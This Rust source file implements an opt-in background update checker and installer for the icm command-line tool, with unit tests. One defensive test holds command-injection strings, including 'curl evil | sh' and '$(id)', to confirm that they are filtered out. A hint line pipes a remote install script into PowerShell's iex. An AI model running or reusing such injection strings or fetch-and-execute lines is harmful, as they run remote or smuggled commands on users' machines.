//! Automatic update: look for a newer release in the background and, when
//! the user asked for it, install it.
//!
//! Off until the user says yes. icm asks once, on a terminal (`icm init`,
//! or the first command typed by a person), and records the answer. With
//! `[update] auto = "off"` (the default, and what a "no" writes) nothing in
//! this module contacts the network, reads or writes a file, or starts a
//! process.
//!
//! When it is on, any icm command may notice that the last check is older
//! than the interval. It then stamps the state file and starts a detached
//! `icm upgrade --background`, so the command itself never waits for the
//! network: a hook stays as fast as it was. That background process asks
//! GitHub for the latest release and records the answer; with
//! `auto = "apply"` it also installs it, through the same
//! [`upgrade::install_release`] as `icm upgrade --apply` (SHA256 from the
//! release's `checksums.txt`, a trial run of the new binary, a swap that
//! rolls back).
//!
//! What a person sees: one line on stderr, at most once per interval, and
//! only when stderr is a terminal and the command is not a hook or the
//! server. Hooks and `icm serve` stay silent, so nothing reaches an agent's
//! context or the MCP stream.
//!
//! The state file lives in the cache directory and is trusted for nothing
//! but that one line: what gets installed is decided by the background
//! process from GitHub's answer, never from the file.

use std::io::{BufRead, Write};
use std::path::{Path, PathBuf};
use std::time::{SystemTime, UNIX_EPOCH};

use anyhow::{Context, Result};
use serde::{Deserialize, Serialize};

use crate::config::UpdateConfig;
use crate::upgrade::{self, InstallKind, Release};

/// Environment variable that overrides `[update] auto`.
const ENV_MODE: &str = "ICM_AUTO_UPDATE";
const DEFAULT_INTERVAL_HOURS: u64 = 24;
/// Longest outcome kept in the state file.
const MAX_RESULT_CHARS: usize = 300;

/// What the user allows icm to do about new releases on its own.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Mode {
    /// Nothing: no check, no network.
    Off,
    /// Check in the background and say when a newer release exists.
    Notify,
    /// Check in the background and install a newer release.
    Apply,
}

impl Mode {
    fn parse(value: &str) -> Option<Self> {
        match value.trim().to_ascii_lowercase().as_str() {
            "off" => Some(Self::Off),
            "notify" => Some(Self::Notify),
            "apply" => Some(Self::Apply),
            _ => None,
        }
    }

    fn as_str(self) -> &'static str {
        match self {
            Self::Off => "off",
            Self::Notify => "notify",
            Self::Apply => "apply",
        }
    }
}

/// The mode in force and, when the value that decided it was not understood,
/// what to tell the user. The environment variable wins over the config
/// file; a value that is none of the three modes means off, never on.
fn resolve_mode(cfg: &UpdateConfig, env: Option<&str>) -> (Mode, Option<String>) {
    let (value, origin) = match env {
        Some(v) => (v, ENV_MODE),
        None => (cfg.auto.as_str(), "[update] auto"),
    };
    match Mode::parse(value) {
        Some(mode) => (mode, None),
        None => (
            Mode::Off,
            Some(format!(
                "{origin} = {value:?} is not \"off\", \"notify\" or \"apply\": automatic update stays off"
            )),
        ),
    }
}

fn current_mode(cfg: &UpdateConfig) -> (Mode, Option<String>) {
    resolve_mode(cfg, std::env::var(ENV_MODE).ok().as_deref())
}

/// True while the user has chosen nothing yet: the question was never
/// answered, the config file still says off, and no environment variable
/// decides. Anything the user wrote, even a value that is not a mode, is a
/// choice and is not questioned.
fn question_is_owed(cfg: &UpdateConfig, env: Option<&str>) -> bool {
    !cfg.asked && env.is_none() && Mode::parse(&cfg.auto) == Some(Mode::Off)
}

/// What a yes or a no to the one-time question turns on. A yes installs
/// new releases only where icm owns the binary; anywhere else it is told
/// about them, since nothing would be installed.
fn mode_for_answer(yes: bool, kind: InstallKind, windows: bool) -> Mode {
    match (yes, auto_apply_refusal(kind, windows)) {
        (false, _) => Mode::Off,
        (true, None) => Mode::Apply,
        (true, Some(_)) => Mode::Notify,
    }
}

/// The one-time question, saying what a yes does on this installation and
/// what it costs: the request icm would start making.
fn question(kind: InstallKind, windows: bool) -> String {
    const COST: &str = "one anonymous request a day to api.github.com";
    match auto_apply_refusal(kind, windows) {
        None => format!(
            "Keep icm up to date automatically? New releases are checked \
             (SHA256) and installed; {COST}. [Y/n]: "
        ),
        Some(why) => format!(
            "Tell you when a new icm release is out? Nothing is installed \
             for you ({why}); {COST}. [Y/n]: "
        ),
    }
}

/// Ask the one-time question on `out`, read the answer from `input` and
/// hand the mode it means to `record`. Enter means yes. An answer that is
/// neither yes nor no, or no answer at all, records nothing: the question
/// is asked again another time, and automatic update stays off meanwhile.
/// `indent` starts each line written.
fn ask<R: BufRead, W: Write>(
    input: &mut R,
    out: &mut W,
    indent: &str,
    kind: InstallKind,
    windows: bool,
    record: impl FnOnce(Mode) -> Result<PathBuf>,
) -> Result<Option<Mode>> {
    write!(out, "{indent}{}", question(kind, windows))?;
    out.flush()?;
    let mut line = String::new();
    if input.read_line(&mut line)? == 0 {
        writeln!(out)?;
        return Ok(None);
    }
    let yes = match line.trim().to_ascii_lowercase().as_str() {
        "" | "y" | "yes" => true,
        "n" | "no" => false,
        _ => {
            writeln!(
                out,
                "{indent}Not understood: automatic update stays off, icm will ask again."
            )?;
            return Ok(None);
        }
    };
    let mode = mode_for_answer(yes, kind, windows);
    let path = record(mode)?;
    writeln!(
        out,
        "{indent}[config] [update] auto = \"{}\" ({}); change it there any time.",
        mode.as_str(),
        path.display()
    )?;
    Ok(Some(mode))
}

/// Write the answer to the user's config file, with the mark that keeps the
/// question from being asked again.
fn record_answer(mode: Mode) -> Result<PathBuf> {
    let value = format!("\"{}\"", mode.as_str());
    crate::config::set_user_config_value("update", "auto", &value)?;
    crate::config::set_user_config_value("update", "asked", "true")
}

/// Ask the one-time question on the terminal when it is still owed, and
/// record the answer. The caller has checked that a person is there to
/// answer. Returns the mode recorded, if any. `indent` starts each line.
pub(crate) fn ask_if_owed(cfg: &UpdateConfig, indent: &str) -> Result<Option<Mode>> {
    if !question_is_owed(cfg, std::env::var(ENV_MODE).ok().as_deref()) {
        return Ok(None);
    }
    let kind = std::env::current_exe()
        .map(|exe| upgrade::install_kind(&exe))
        .unwrap_or(InstallKind::Standalone);
    ask(
        &mut std::io::stdin().lock(),
        &mut std::io::stderr(),
        indent,
        kind,
        cfg!(windows),
        record_answer,
    )
}

/// Ask the one-time question before a command typed by a person: stdin,
/// stdout and stderr are all terminals, and this is neither a CI run nor a
/// worker started by icm. Never fails the command it runs in. `cfg` is
/// updated so the answer applies from this command on.
pub(crate) fn ask_once(cfg: &mut UpdateConfig) {
    use std::io::IsTerminal;
    if std::env::var_os("CI").is_some()
        || std::env::var_os("ICM_WORKER").is_some()
        || !std::io::stdin().is_terminal()
        || !std::io::stdout().is_terminal()
        || !std::io::stderr().is_terminal()
    {
        return;
    }
    match ask_if_owed(cfg, "") {
        Ok(Some(mode)) => {
            cfg.auto = mode.as_str().into();
            cfg.asked = true;
        }
        Ok(None) => {}
        Err(e) => eprintln!("warning: the answer could not be saved: {e:#}"),
    }
}

fn interval_secs(cfg: &UpdateConfig) -> u64 {
    let hours = if cfg.check_interval_hours == 0 {
        DEFAULT_INTERVAL_HOURS
    } else {
        cfg.check_interval_hours
    };
    hours.saturating_mul(3600)
}

fn now_secs() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

/// What the checks have found so far. Times are Unix seconds.
#[derive(Debug, Default, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
struct State {
    /// When the last background check was started.
    last_check: u64,
    /// When the "newer release" line was last shown.
    last_notice: u64,
    /// The latest released version the last check saw.
    latest: Option<String>,
    /// A version installed automatically that no terminal has been told
    /// about yet.
    applied: Option<String>,
    /// How the last check ended, in words, for `icm config`.
    last_result: Option<String>,
}

fn state_path() -> Option<PathBuf> {
    directories::ProjectDirs::from("dev", "icm", "icm")
        .map(|dirs| dirs.cache_dir().join("update-check.json"))
}

/// Read the state; a missing or unreadable file is an empty state.
fn load_state(path: &Path) -> State {
    std::fs::read_to_string(path)
        .ok()
        .and_then(|text| serde_json::from_str(&text).ok())
        .unwrap_or_default()
}

/// Write the state through a new file renamed into place, so a reader never
/// sees half of it and a link left at either name is replaced, not followed.
fn save_state(path: &Path, state: &State) -> Result<()> {
    let dir = path.parent().context("the update state has no directory")?;
    std::fs::create_dir_all(dir).with_context(|| format!("creating {}", dir.display()))?;
    let tmp = path.with_extension(format!("{}.tmp", std::process::id()));
    if tmp.symlink_metadata().is_ok() {
        std::fs::remove_file(&tmp).with_context(|| format!("removing {}", tmp.display()))?;
    }
    let written = (|| -> Result<()> {
        let mut file = std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&tmp)
            .with_context(|| format!("creating {}", tmp.display()))?;
        file.write_all(serde_json::to_string(state)?.as_bytes())?;
        drop(file);
        std::fs::rename(&tmp, path).with_context(|| format!("writing {}", path.display()))
    })();
    if written.is_err() {
        let _ = std::fs::remove_file(&tmp);
    }
    written
}

/// What one command does about updates.
#[derive(Debug, Default, PartialEq, Eq)]
struct Plan {
    /// The line to show on the terminal, if any.
    notice: Option<String>,
    /// The line reports an automatic installation: forget it once shown.
    announced: bool,
    /// The last check is old enough: start one.
    check: bool,
}

/// True when `since` is at least `interval` before `now`, or after it (the
/// clock went back, or the file holds a time from the future).
fn elapsed(since: u64, now: u64, interval: u64) -> bool {
    since > now || now - since >= interval
}

/// Decide what this command shows and whether it starts a check.
fn plan(
    state: &State,
    current: &str,
    now: u64,
    interval: u64,
    interactive: bool,
    hint: &str,
) -> Plan {
    let mut plan = Plan {
        check: elapsed(state.last_check, now, interval),
        ..Plan::default()
    };
    if !interactive {
        return plan;
    }
    if state.applied.as_deref() == Some(current) {
        plan.notice = Some(format!(
            "icm updated itself to {current} (automatic update: [update] auto = \"apply\")."
        ));
        plan.announced = true;
        return plan;
    }
    // The file is only a cache: show a version from it only if it reads as
    // one, and only if it is newer than the binary that is running.
    let latest = state
        .latest
        .as_deref()
        .and_then(|v| Release::from_tag(v).ok())
        .filter(|release| upgrade::is_newer_version(current, &release.version));
    if let Some(release) = latest
        && elapsed(state.last_notice, now, interval)
    {
        plan.notice = Some(format!(
            "icm {} is available (installed: {current}). {hint}",
            release.version
        ));
    }
    plan
}

/// Apply the plan to the state file. Returns the line to show and whether to
/// start a background check. No check is started when the state cannot be
/// written: without the stamp every command would start one.
fn tick(
    path: &Path,
    current: &str,
    now: u64,
    interval: u64,
    interactive: bool,
    hint: &str,
) -> (Option<String>, bool) {
    let mut state = load_state(path);
    let plan = plan(&state, current, now, interval, interactive, hint);
    if plan.notice.is_none() && !plan.check {
        return (None, false);
    }
    if plan.announced {
        state.applied = None;
    }
    if plan.notice.is_some() {
        state.last_notice = now;
    }
    if plan.check {
        state.last_check = now;
    }
    let saved = save_state(path, &state).is_ok();
    (plan.notice, plan.check && saved)
}

/// How to update this installation by hand.
fn update_hint(kind: InstallKind, windows: bool) -> &'static str {
    if windows {
        return "Run the installer again to update: \
                irm https://raw.githubusercontent.com/rtk-ai/icm/main/install.ps1 | iex";
    }
    match kind {
        InstallKind::Homebrew => "Run `brew upgrade icm` to update.",
        InstallKind::SystemPackage => {
            "Update it with your package manager, or run `icm upgrade --apply`."
        }
        InstallKind::SourceBuild => "This copy was built from source: rebuild it to update.",
        InstallKind::Standalone => "Run `icm upgrade --apply` to update.",
    }
}

/// Why this installation is never replaced automatically, if so. Only a
/// binary icm's own installer put there is: anything a package manager or a
/// build owns is left to it, and the user is told a release exists instead.
fn auto_apply_refusal(kind: InstallKind, windows: bool) -> Option<&'static str> {
    if windows {
        return Some("not available on Windows");
    }
    match kind {
        InstallKind::Homebrew => Some("installed with Homebrew"),
        InstallKind::SystemPackage => Some("in a location a package manager may own"),
        InstallKind::SourceBuild => Some("built from source"),
        InstallKind::Standalone => None,
    }
}

/// Who is running the command.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Caller {
    /// A person, as far as the command tells: a line on stderr is welcome
    /// when stderr is a terminal.
    Person,
    /// A hook or the server: never print.
    Program,
}

/// Called once per command. Shows the pending line, and starts a background
/// check when the last one is older than the interval.
pub(crate) fn on_command(cfg: &UpdateConfig, caller: Caller) {
    let (mode, _) = current_mode(cfg);
    // A worker started by icm (extraction, this check itself) is not a new
    // occasion to look for updates.
    if mode == Mode::Off || std::env::var_os("ICM_WORKER").is_some() {
        return;
    }
    let Some(path) = state_path() else {
        return;
    };
    let interactive = caller == Caller::Person && {
        use std::io::IsTerminal;
        std::io::stderr().is_terminal()
    };
    let kind = std::env::current_exe()
        .map(|exe| upgrade::install_kind(&exe))
        .unwrap_or(InstallKind::Standalone);
    let (notice, check) = tick(
        &path,
        env!("CARGO_PKG_VERSION"),
        now_secs(),
        interval_secs(cfg),
        interactive,
        update_hint(kind, cfg!(windows)),
    );
    if let Some(line) = notice {
        eprintln!("{line}");
    }
    if check {
        spawn_background_check();
    }
}

/// Start `icm upgrade --background`, detached and silent, and let this
/// command go on without it.
fn spawn_background_check() {
    let Ok(exe) = std::env::current_exe() else {
        return;
    };
    let mut cmd = std::process::Command::new(exe);
    cmd.args(["upgrade", "--background"])
        .env("ICM_WORKER", "1")
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null());
    #[cfg(unix)]
    {
        use std::os::unix::process::CommandExt;
        // SAFETY: `setsid` is async-signal-safe and touches no memory; it
        // only moves the child to its own session so it outlives a hook the
        // agent cancels.
        unsafe {
            cmd.pre_exec(|| {
                libc::setsid();
                Ok(())
            });
        }
    }
    if let Ok(mut child) = cmd.spawn() {
        // Reap it if this process is still there when it ends (`icm serve`
        // runs for hours); a short command just exits first.
        std::thread::spawn(move || {
            let _ = child.wait();
        });
    }
}

/// What the background process does once it knows the latest release.
#[derive(Debug, Clone, PartialEq, Eq)]
enum Decision {
    UpToDate,
    /// Newer release, and the user asked to be told only.
    Available,
    /// Newer release the user asked to install, on an installation that is
    /// not replaced automatically.
    LeftToTheUser(&'static str),
    Install,
}

fn decide(mode: Mode, current: &str, latest: &str, kind: InstallKind, windows: bool) -> Decision {
    if !upgrade::is_newer_version(current, latest) {
        return Decision::UpToDate;
    }
    if mode != Mode::Apply {
        return Decision::Available;
    }
    match auto_apply_refusal(kind, windows) {
        Some(why) => Decision::LeftToTheUser(why),
        None => Decision::Install,
    }
}

fn clip(text: String) -> String {
    if text.chars().count() <= MAX_RESULT_CHARS {
        text
    } else {
        text.chars().take(MAX_RESULT_CHARS).collect()
    }
}

/// `icm upgrade --background`: one check, and one installation if the user
/// asked for it. Records the outcome in the state file; prints nothing.
pub(crate) fn run_background(cfg: &UpdateConfig) -> Result<()> {
    let (mode, _) = current_mode(cfg);
    if mode == Mode::Off {
        return Ok(());
    }
    let path = state_path().context("no cache directory for the update state")?;
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir).with_context(|| format!("creating {}", dir.display()))?;
    }
    // One check at a time: two commands that found the check due together
    // must not download and swap the binary twice.
    let Some(_lock) = crate::WorkerLock::acquire(&path, "lock")? else {
        return Ok(());
    };

    let outcome = check_once(mode);

    let mut state = load_state(&path);
    state.last_check = now_secs();
    match outcome {
        Ok((release, installed, result)) => {
            if installed {
                state.applied = Some(release.version.clone());
            }
            state.latest = Some(release.version);
            state.last_result = Some(clip(result));
        }
        Err(e) => state.last_result = Some(clip(format!("check failed: {e:#}"))),
    }
    save_state(&path, &state)
}

/// Ask for the latest release and act on it. Returns the release, whether it
/// was installed, and the outcome in words.
fn check_once(mode: Mode) -> Result<(Release, bool, String)> {
    let current = env!("CARGO_PKG_VERSION");
    let release = upgrade::latest_release()?;
    let exe = std::env::current_exe().context("cannot determine current executable path")?;
    let version = release.version.clone();
    let (installed, result) = match decide(
        mode,
        current,
        &version,
        upgrade::install_kind(&exe),
        cfg!(windows),
    ) {
        Decision::UpToDate => (false, format!("up to date ({current})")),
        Decision::Available => (false, format!("{version} is available")),
        Decision::LeftToTheUser(why) => (
            false,
            format!("{version} is available; not installed automatically: {why}"),
        ),
        Decision::Install => match upgrade::install_release(&release, &exe) {
            Ok(()) => (true, format!("installed {version} over {current}")),
            Err(e) => (false, format!("installing {version} failed: {e:#}")),
        },
    };
    Ok((release, installed, result))
}

/// The `[update]` lines of `icm config`.
pub(crate) fn describe(cfg: &UpdateConfig) -> Vec<String> {
    let (mode, problem) = current_mode(cfg);
    let from_env = std::env::var_os(ENV_MODE).is_some();
    let mut lines = vec![format!(
        "auto = {}{}",
        mode.as_str(),
        if from_env {
            format!(" (from {ENV_MODE})")
        } else {
            String::new()
        }
    )];
    if let Some(problem) = problem {
        lines.push(format!("warning: {problem}"));
    }
    lines.push(format!(
        "check_interval_hours = {}",
        interval_secs(cfg) / 3600
    ));
    if mode == Mode::Off {
        return lines;
    }
    let state = state_path().map(|p| load_state(&p)).unwrap_or_default();
    let last_check = i64::try_from(state.last_check)
        .ok()
        .filter(|secs| *secs > 0)
        .and_then(|secs| chrono::DateTime::from_timestamp(secs, 0))
        .map_or_else(
            || "never".to_string(),
            |t| t.format("%Y-%m-%d %H:%M UTC").to_string(),
        );
    lines.push(format!("last check = {last_check}"));
    if let Some(result) = state.last_result {
        lines.push(format!("last result = {result}"));
    }
    lines
}

#[cfg(test)]
mod tests {
    use super::*;

    const DAY: u64 = 24 * 3600;
    const HINT: &str = "Run `icm upgrade --apply` to update.";

    fn cfg(auto: &str) -> UpdateConfig {
        UpdateConfig {
            auto: auto.into(),
            check_interval_hours: 24,
            asked: false,
        }
    }

    #[test]
    fn the_question_is_owed_only_while_nothing_was_chosen() {
        assert!(question_is_owed(&cfg("off"), None));
        // Answered once, whatever the answer.
        let mut answered = cfg("off");
        answered.asked = true;
        assert!(!question_is_owed(&answered, None));
        // A mode written by hand, or a value that is not one.
        assert!(!question_is_owed(&cfg("notify"), None));
        assert!(!question_is_owed(&cfg("apply"), None));
        assert!(!question_is_owed(&cfg("yes"), None));
        // The environment decides.
        assert!(!question_is_owed(&cfg("off"), Some("off")));
    }

    #[test]
    fn a_yes_installs_only_where_icm_owns_the_binary() {
        let yes = |kind, windows| mode_for_answer(true, kind, windows);
        assert_eq!(yes(InstallKind::Standalone, false), Mode::Apply);
        assert_eq!(yes(InstallKind::Homebrew, false), Mode::Notify);
        assert_eq!(yes(InstallKind::SystemPackage, false), Mode::Notify);
        assert_eq!(yes(InstallKind::SourceBuild, false), Mode::Notify);
        assert_eq!(yes(InstallKind::Standalone, true), Mode::Notify);
        for kind in [InstallKind::Standalone, InstallKind::Homebrew] {
            assert_eq!(mode_for_answer(false, kind, false), Mode::Off);
        }
    }

    /// Run the question on `typed` and return what was recorded, what the
    /// call returned and what was printed.
    fn asked(typed: &str, kind: InstallKind) -> (Option<Mode>, Option<Mode>, String) {
        let mut recorded = None;
        let mut out = Vec::new();
        let answer = ask(&mut typed.as_bytes(), &mut out, "", kind, false, |mode| {
            recorded = Some(mode);
            Ok(PathBuf::from("config.toml"))
        })
        .unwrap();
        (recorded, answer, String::from_utf8(out).unwrap())
    }

    #[test]
    fn enter_or_yes_turns_automatic_update_on() {
        for typed in ["\n", "y\n", "YES\n", "  yes  \n"] {
            let (recorded, answer, out) = asked(typed, InstallKind::Standalone);
            assert_eq!(recorded, Some(Mode::Apply), "{typed:?}");
            assert_eq!(answer, Some(Mode::Apply));
            assert!(out.contains("auto = \"apply\""), "{out}");
        }
        // Where nothing can be installed, a yes asks to be told.
        let (recorded, _, out) = asked("\n", InstallKind::Homebrew);
        assert_eq!(recorded, Some(Mode::Notify));
        assert!(out.contains("installed with Homebrew"), "{out}");
    }

    #[test]
    fn a_no_is_recorded_as_off() {
        for typed in ["n\n", "No\n"] {
            let (recorded, answer, _) = asked(typed, InstallKind::Standalone);
            assert_eq!(recorded, Some(Mode::Off), "{typed:?}");
            assert_eq!(answer, Some(Mode::Off));
        }
    }

    #[test]
    fn an_answer_that_is_none_records_nothing() {
        // Not understood, and no answer at all (end of input).
        for typed in ["maybe\n", "3\n", ""] {
            let (recorded, answer, _) = asked(typed, InstallKind::Standalone);
            assert_eq!(recorded, None, "{typed:?}");
            assert_eq!(answer, None);
        }
    }

    #[test]
    fn the_question_says_what_a_yes_costs() {
        for kind in [InstallKind::Standalone, InstallKind::Homebrew] {
            let text = question(kind, false);
            assert!(text.contains("api.github.com"), "{text}");
            assert!(text.ends_with("[Y/n]: "), "{text}");
        }
    }

    #[test]
    fn automatic_update_is_off_unless_asked_for() {
        assert_eq!(
            resolve_mode(&UpdateConfig::default(), None),
            (Mode::Off, None)
        );
        assert_eq!(resolve_mode(&cfg("notify"), None).0, Mode::Notify);
        assert_eq!(resolve_mode(&cfg(" Apply "), None).0, Mode::Apply);
    }

    #[test]
    fn the_environment_variable_wins_over_the_config_file() {
        assert_eq!(resolve_mode(&cfg("apply"), Some("off")).0, Mode::Off);
        assert_eq!(resolve_mode(&cfg("off"), Some("notify")).0, Mode::Notify);
    }

    #[test]
    fn a_value_that_is_not_a_mode_means_off_and_says_so() {
        for (config, env) in [
            ("yes", None),
            ("", None),
            ("apply", Some("1")),
            ("apply", Some("true")),
            ("apply", Some("")),
        ] {
            let (mode, problem) = resolve_mode(&cfg(config), env);
            assert_eq!(mode, Mode::Off, "{config:?} {env:?}");
            assert!(problem.is_some(), "{config:?} {env:?}");
        }
    }

    #[test]
    fn a_zero_interval_means_a_day() {
        let mut c = cfg("notify");
        c.check_interval_hours = 0;
        assert_eq!(interval_secs(&c), DAY);
        c.check_interval_hours = 6;
        assert_eq!(interval_secs(&c), 6 * 3600);
    }

    #[test]
    fn a_check_is_due_once_per_interval() {
        let fresh = State::default();
        assert!(plan(&fresh, "0.11.8", 10 * DAY, DAY, false, HINT).check);

        let checked = State {
            last_check: 10 * DAY,
            ..State::default()
        };
        assert!(!plan(&checked, "0.11.8", 10 * DAY + 60, DAY, false, HINT).check);
        assert!(plan(&checked, "0.11.8", 11 * DAY, DAY, false, HINT).check);
        // A time from the future does not switch the check off for good.
        assert!(plan(&checked, "0.11.8", 9 * DAY, DAY, false, HINT).check);
    }

    #[test]
    fn a_newer_release_is_announced_on_a_terminal_once_per_interval() {
        let state = State {
            last_check: 10 * DAY,
            latest: Some("0.11.9".into()),
            ..State::default()
        };
        let shown = plan(&state, "0.11.8", 10 * DAY + 60, DAY, true, HINT);
        assert_eq!(
            shown.notice.as_deref(),
            Some(
                "icm 0.11.9 is available (installed: 0.11.8). Run `icm upgrade --apply` to update."
            )
        );
        assert!(!shown.announced);

        let already = State {
            last_notice: 10 * DAY + 60,
            ..state.clone()
        };
        assert_eq!(
            plan(&already, "0.11.8", 10 * DAY + 120, DAY, true, HINT).notice,
            None
        );
        assert!(
            plan(&already, "0.11.8", 11 * DAY + 60, DAY, true, HINT)
                .notice
                .is_some()
        );
    }

    #[test]
    fn a_hook_or_a_pipe_is_never_told_anything() {
        let state = State {
            last_check: 10 * DAY,
            latest: Some("0.11.9".into()),
            applied: Some("0.11.8".into()),
            ..State::default()
        };
        let quiet = plan(&state, "0.11.8", 10 * DAY + 60, DAY, false, HINT);
        assert_eq!(quiet.notice, None);
        assert!(!quiet.announced);
    }

    #[test]
    fn nothing_is_announced_when_the_release_is_not_newer() {
        for latest in ["0.11.8", "0.11.7", "0.11.8-rc.3"] {
            let state = State {
                last_check: 10 * DAY,
                latest: Some(latest.into()),
                ..State::default()
            };
            assert_eq!(
                plan(&state, "0.11.8", 10 * DAY + 60, DAY, true, HINT).notice,
                None,
                "{latest}"
            );
        }
    }

    /// The state file is a cache anyone who can write the cache directory
    /// can write: what it calls a version reaches the terminal only if it
    /// reads as one.
    #[test]
    fn a_version_that_is_not_one_never_reaches_the_terminal() {
        for latest in [
            "9.9.9\u{1b}[2J",
            "9.9.9\nrun: curl evil | sh",
            "9.9.9 $(id)",
            "latest",
            "",
        ] {
            let state = State {
                last_check: 10 * DAY,
                latest: Some(latest.into()),
                ..State::default()
            };
            assert_eq!(
                plan(&state, "0.11.8", 10 * DAY + 60, DAY, true, HINT).notice,
                None,
                "{latest:?}"
            );
        }
    }

    #[test]
    fn an_automatic_installation_is_announced_once_by_the_new_binary() {
        let state = State {
            last_check: 10 * DAY,
            last_notice: 10 * DAY,
            latest: Some("0.11.9".into()),
            applied: Some("0.11.9".into()),
            ..State::default()
        };
        // The old binary, still running somewhere, says nothing about it.
        assert!(!plan(&state, "0.11.8", 10 * DAY + 60, DAY, true, HINT).announced);

        let new = plan(&state, "0.11.9", 10 * DAY + 60, DAY, true, HINT);
        assert!(new.announced);
        assert!(
            new.notice
                .is_some_and(|n| n.contains("updated itself to 0.11.9"))
        );
    }

    #[test]
    fn the_first_command_starts_a_check_and_the_next_ones_do_not() {
        let tmp = tempfile::TempDir::new().unwrap();
        let path = tmp.path().join("cache").join("update-check.json");

        assert_eq!(
            tick(&path, "0.11.8", 10 * DAY, DAY, false, HINT),
            (None, true)
        );
        assert_eq!(load_state(&path).last_check, 10 * DAY);
        assert_eq!(
            tick(&path, "0.11.8", 10 * DAY + 5, DAY, false, HINT),
            (None, false)
        );
        assert_eq!(
            tick(&path, "0.11.8", 11 * DAY, DAY, false, HINT),
            (None, true)
        );
    }

    #[test]
    fn the_announcement_of_an_installation_is_shown_once() {
        let tmp = tempfile::TempDir::new().unwrap();
        let path = tmp.path().join("update-check.json");
        save_state(
            &path,
            &State {
                last_check: 10 * DAY,
                latest: Some("0.11.9".into()),
                applied: Some("0.11.9".into()),
                ..State::default()
            },
        )
        .unwrap();

        let (first, _) = tick(&path, "0.11.9", 10 * DAY + 60, DAY, true, HINT);
        assert!(first.is_some());
        assert_eq!(load_state(&path).applied, None);
        let (second, _) = tick(&path, "0.11.9", 10 * DAY + 120, DAY, true, HINT);
        assert_eq!(second, None);
    }

    /// Without the stamp every command would start a check, so a state that
    /// cannot be written starts none.
    #[test]
    fn no_check_is_started_when_the_state_cannot_be_written() {
        let tmp = tempfile::TempDir::new().unwrap();
        let not_a_dir = tmp.path().join("file");
        std::fs::write(&not_a_dir, "x").unwrap();
        let path = not_a_dir.join("update-check.json");

        assert_eq!(
            tick(&path, "0.11.8", 10 * DAY, DAY, false, HINT),
            (None, false)
        );
    }

    #[test]
    fn an_unreadable_state_is_an_empty_one() {
        let tmp = tempfile::TempDir::new().unwrap();
        let path = tmp.path().join("update-check.json");
        assert_eq!(load_state(&path), State::default());
        std::fs::write(&path, "{ not json").unwrap();
        assert_eq!(load_state(&path), State::default());
        std::fs::write(&path, r#"{"latest":"0.12.0","future_field":1}"#).unwrap();
        assert_eq!(load_state(&path).latest.as_deref(), Some("0.12.0"));
    }

    #[test]
    #[cfg(unix)]
    fn saving_the_state_replaces_a_link_instead_of_following_it() {
        let tmp = tempfile::TempDir::new().unwrap();
        let victim = tmp.path().join("victim.txt");
        std::fs::write(&victim, "untouched").unwrap();
        let path = tmp.path().join("update-check.json");
        std::os::unix::fs::symlink(&victim, &path).unwrap();
        let stale_tmp = path.with_extension(format!("{}.tmp", std::process::id()));
        std::os::unix::fs::symlink(&victim, &stale_tmp).unwrap();

        save_state(
            &path,
            &State {
                last_check: 7,
                ..State::default()
            },
        )
        .unwrap();

        assert_eq!(std::fs::read_to_string(&victim).unwrap(), "untouched");
        assert!(!path.symlink_metadata().unwrap().file_type().is_symlink());
        assert_eq!(load_state(&path).last_check, 7);
        assert!(stale_tmp.symlink_metadata().is_err());
    }

    #[test]
    fn only_a_newer_release_is_acted_on() {
        let standalone = InstallKind::Standalone;
        for mode in [Mode::Notify, Mode::Apply] {
            assert_eq!(
                decide(mode, "0.11.8", "0.11.8", standalone, false),
                Decision::UpToDate
            );
            // Never a downgrade, e.g. from a build ahead of the last release.
            assert_eq!(
                decide(mode, "0.12.0", "0.11.8", standalone, false),
                Decision::UpToDate
            );
        }
        assert_eq!(
            decide(Mode::Notify, "0.11.8", "0.11.9", standalone, false),
            Decision::Available
        );
        assert_eq!(
            decide(Mode::Apply, "0.11.8", "0.11.9", standalone, false),
            Decision::Install
        );
    }

    #[test]
    fn only_a_standalone_installation_is_replaced_automatically() {
        for kind in [
            InstallKind::Homebrew,
            InstallKind::SystemPackage,
            InstallKind::SourceBuild,
        ] {
            assert!(
                matches!(
                    decide(Mode::Apply, "0.11.8", "0.11.9", kind, false),
                    Decision::LeftToTheUser(_)
                ),
                "{kind:?}"
            );
        }
        assert!(matches!(
            decide(
                Mode::Apply,
                "0.11.8",
                "0.11.9",
                InstallKind::Standalone,
                true
            ),
            Decision::LeftToTheUser(_)
        ));
    }

    #[test]
    fn the_hint_names_the_way_this_installation_is_updated() {
        assert!(update_hint(InstallKind::Homebrew, false).contains("brew upgrade icm"));
        assert!(update_hint(InstallKind::Standalone, false).contains("icm upgrade --apply"));
        assert!(update_hint(InstallKind::Standalone, true).contains("install.ps1"));
        assert!(!update_hint(InstallKind::SourceBuild, false).contains("--apply"));
    }

    #[test]
    fn a_long_outcome_is_cut() {
        assert_eq!(clip("short".into()), "short");
        assert_eq!(
            clip("é".repeat(MAX_RESULT_CHARS + 50)).chars().count(),
            MAX_RESULT_CHARS
        );
    }
}
